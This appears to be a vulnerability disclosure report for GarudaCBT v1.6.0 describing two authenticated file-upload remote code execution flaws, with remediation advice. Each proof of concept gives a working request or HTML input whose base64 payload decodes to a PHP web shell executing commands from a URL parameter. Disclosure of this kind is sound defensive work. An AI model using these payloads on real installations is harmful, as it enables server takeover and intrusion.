# Security Analysis Report - GarudaCBT v1.6.0

## 1. Remote Code Execution (RCE) in `Datasiswa/update_foto`

### Description
The `update_foto` method in `application/controllers/Datasiswa.php` is vulnerable to Remote Code Execution. It processes a `siswa` array from POST data and uses the user-provided `ext` field as a file extension when saving a base64-encoded file to disk.

### Vulnerable Code snippet
```php
blF3o: $extension = $value["ext"];
...
Annkc: $output_file = trim($value["nis"] ?? "00") . "." . $extension;
...
xbsUt: file_put_contents("./uploads/foto_siswa/" . $output_file, base64_decode($base64_image_string));
```

### Proof of Concept (PoC)
1. Authenticate as Guru or Admin.
2. Send a POST request to `/Datasiswa/update_foto` with the following body:
   `siswa[0][nis]=shell&siswa[0][ext]=php&siswa[0][foto]=PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+`
3. Access the shell at `/uploads/foto_siswa/shell.php?cmd=whoami`.

---

## 2. Remote Code Execution (RCE) via Insecure MIME Type Processing

### Description
Several controllers (`Cbtbanksoal.php`, `Kelasmateri.php`, `Dataguru.php`) contain logic to decode base64 images embedded in HTML content. The extension of the generated file is derived directly from the MIME type provided in the data URI without proper validation.

### Vulnerable Logic
If the data URI is `data:image/php;base64,...`, the application identifies the extension as `php` and saves the file with a `.php` extension.

### Proof of Concept (PoC)
1. Authenticate as Guru or Admin.
2. Create or edit a Question (Bank Soal) or Learning Material.
3. In the HTML editor, insert:
   `<img src="data:image/php;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+">`
4. Save the item.
5. The application will save a file like `uploads/bank_soal/img_...php` containing the PHP code.

---

## Recommendations
1. **Implement Extension Whitelisting**: Only allow specific image extensions (`jpg`, `jpeg`, `png`, `gif`).
2. **Validate MIME Types**: Use server-side validation (e.g., `getimagesize()` or `finfo`) to verify that the uploaded content is actually an image.
3. **Secure Filename Generation**: Do not use user-provided strings (like `nis`) directly as filenames. Use generated UUIDs or hashes.
4. **Remove Installer**: Delete the `installer/` directory from the production server.
